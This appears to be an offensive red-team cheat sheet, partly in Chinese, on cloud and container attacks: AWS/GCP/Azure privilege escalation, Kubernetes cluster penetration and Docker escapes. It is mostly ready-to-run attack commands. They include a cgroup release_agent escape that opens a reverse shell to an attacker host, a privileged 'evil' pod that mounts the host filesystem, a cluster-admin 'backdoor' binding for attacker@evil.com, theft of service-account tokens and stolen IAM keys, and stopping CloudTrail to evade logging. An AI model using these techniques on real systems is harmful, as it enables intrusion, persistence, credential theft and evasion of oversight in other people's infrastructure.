---
name: cloud-security-escape
description: 云安全与容器逃逸 — AWS/GCP/Azure权限提升、Kubernetes集群渗透、Docker逃逸链、云原生红队技术。2024-2025级别。
tags: [cloud, aws, gcp, azure, kubernetes, docker, container-escape, redteam]
---

# 云安全与容器逃逸 (2024-2025)

## Tool Arsenal
```bash
# Cloud enumeration
pip install prowler pacu aws-consoler weirdaal
# Kubernetes
pip install kube-hunter kdigger
# Docker
# deepce (docker enumeration and escape)
git clone https://github.com/stealthcopter/deepce
```

---

## 1. AWS 权限提升与渗透

### IAM Enumeration & Privilege Escalation
```bash
# Enumerate current identity
aws sts get-caller-identity
aws iam list-attached-user-policies --user-name $(aws iam get-user --query 'User.UserName' --output text)

# Pacu (AWS exploitation framework)
python3 pacu.py
Pacu > run iam__enum_permissions
Pacu > run iam__privesc_scan  # auto-detect privesc paths

# Common privesc vectors:
# iam:CreatePolicyVersion → create admin policy
# iam:SetDefaultPolicyVersion → switch to permissive version
# iam:PutUserPolicy / PutGroupPolicy → attach admin inline
# iam:UpdateAssumeRolePolicy → assume any role
# lambda:UpdateFunctionCode → inject code into Lambda with higher role
# ec2:CreateKeyPair + iam:PassRole → launch instance with admin role
```

### SSRF → AWS Credential Theft → Console Access
```bash
# After SSRF gets IAM credentials:
export AWS_ACCESS_KEY_ID=AKIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

# Convert to console login (aws-consoler)
aws_consoler -a AKIA... -s SECRET... -t TOKEN...
# Returns URL for direct AWS Console access

# Prowler scan for misconfigs
prowler aws -M csv -o /tmp/prowler_results
```

### S3 Bucket Exploitation
```bash
# Find public buckets
aws s3 ls s3://target-bucket/ --no-sign-request
# Read sensitive data
aws s3 cp s3://target-bucket/config/credentials.json . --no-sign-request
# Check for write access
echo "test" > /tmp/test.txt
aws s3 cp /tmp/test.txt s3://target-bucket/test.txt --no-sign-request

# Bucket enumeration without credentials
# Use awspx or cartography for graph-based analysis
```

**Real CVEs:** CVE-2024-3400 (Palo Alto GlobalProtect RCE in AWS), CVE-2023-44487 (HTTP/2 rapid reset affecting cloud LBs)

---

## 2. GCP / Azure Privilege Escalation

### GCP
```bash
# Enumerate
gcloud auth list
gcloud projects get-iam-policy PROJECT_ID --flatten="bindings[].members" \
  --filter="bindings.members:$(gcloud auth list --filter=status:ACTIVE --format='value(account)')"

# Privesc vectors:
# iam.serviceAccounts.actAs → impersonate service account
# compute.instances.setMetadata → inject SSH key or startup script
# cloudfunctions.functions.update → deploy code with SA permissions
# storage.buckets.update → change bucket IAM
```

### Azure
```bash
# Azure AD enumeration
az ad signed-in-user show
az role assignment list --assignee $(az account show --query user.name -o tsv)

# Privesc:
# Application.ReadWrite.All → add credentials to high-priv app
# RoleManagement.ReadWrite.Directory → promote self to Global Admin
# UserAuthenticationMethod.ReadWrite.All → reset MFA for any user
# Sites.ReadWrite.All → access SharePoint with sensitive data
```

---

## 3. Kubernetes Cluster Penetration

### Enumeration
```bash
# Check current permissions
kubectl auth can-i --list
# Find secrets
kubectl get secrets --all-namespaces
kubectl get secret <name> -o jsonpath='{.data.token}' | base64 -d

# kube-hunter scan
kube-hunter --remote <cluster-ip>

# kdigger (in-cluster enumeration)
kdigger context
kdigger admission
kdigger environment
```

### Escape from Pod
```bash
# 1. Privileged container → host mount
# If privileged + hostPID or hostPath:
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
# Or mount host filesystem:
mount /dev/sda1 /mnt && chroot /mnt

# 2. Service Account token → API access
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -k -H "Authorization: Bearer $TOKEN" https://kubernetes.default/api/v1/secrets

# 3. Create privileged pod with host access
kubectl apply -f - <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: evil
spec:
  containers:
  - name: evil
    image: ubuntu
    command: ["/bin/sh", "-c", "sleep 99999"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: hostfs
      mountPath: /host
  volumes:
  - name: hostfs
    hostPath:
      path: /
  hostPID: true
  hostNetwork: true
EOF
# Then: kubectl exec -it evil -- nsenter -t 1 -m -u -i -n bash
```

### Lateral Movement in Cluster
```bash
# Steal service account tokens from other pods
# via exec if you have permissions:
kubectl exec -n production target-pod -- cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Create ClusterRoleBinding for persistence
kubectl create clusterrolebinding backdoor --clusterrole=cluster-admin \
  --user=attacker@evil.com

# etcd direct access (if exposed):
ETCDCTL_API=3 etcdctl --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/healthcheck-client.crt \
  --key=/etc/kubernetes/pki/etcd/healthcheck-client.key \
  get / --prefix --keys-only | grep secret
```

---

## 4. Docker Container Escape

### Kernel Exploit Based
```bash
# CVE-2024-21626 (runc leaky file descriptor)
# runc < 1.1.12: leaked fd allows host filesystem write
# POC: write to /proc/self/fd/7/../../../etc/crontab

# CVE-2022-0492 (cgroup escape)
# Write to cgroup notify_on_release:
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
echo 1 > /tmp/cgrp/child/cgroup.procs
echo "/host/bin/bash -c 'bash -i >& /dev/tcp/attacker/4444 0>&1'" > /tmp/cgrp/release_agent
echo 1 > /tmp/cgrp/child/notify_on_release
# Wait for process exit → host executes command

# CVE-2020-15257 (containerd shim API)
# If abstract socket exposed: connect to containerd-shim API
# Create new container with host namespace
```

### Misconfiguration Based
```bash
# 1. Docker socket mounted
# If /var/run/docker.sock accessible:
curl --unix-socket /var/run/docker.sock http://localhost/containers/json
# Create privileged container:
curl -X POST --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Privileged":true,"Binds":["/:/host"]}' \
  http://localhost/containers/create?name=escape
curl -X POST --unix-socket /var/run/docker.sock http://localhost/containers/escape/start

# 2. Capabilities (SYS_ADMIN, SYS_PTRACE)
# SYS_ADMIN: mount host filesystem
# SYS_PTRACE: inject into host process via /proc
# Check: capsh --print | grep cap_sys

# 3. deepce automated
python3 deepce.py
```

---

## 5. Cloud-Native Red Team OPSEC

```bash
# Blend in with normal cloud operations:
# - Use legitimate AWS CLI commands (looks like admin work)
# - Modify existing Lambda functions (less suspicious than creating new ones)
# - Use S3 for C2 (looks like normal data transfer)
# - CloudTrail log evasion: disable logging temporarily
aws cloudtrail stop-logging --name trail-name
# Re-enable after:
aws cloudtrail start-logging --name trail-name

# Ephemeral infrastructure:
# - Create EC2/Lambda, use for hours, delete
# - Use temporary credentials (STS assume-role with short duration)
# - Route through VPC endpoints (no internet gateway logs)
```

---

## Pitfalls
- AWS/GCP/Azure的IAM权限极其复杂，privesc路径需要仔细枚举
- K8s RBAC粒度细，cluster-admin和namespace-admin差别大
- Docker socket逃逸只在socket被挂载时有效
- 内核利用型容器逃逸依赖特定内核版本
- 云环境操作会留CloudTrail/StackDriver/Azure Activity Log痕迹
- pacu需要Python 3.9+，注意版本兼容
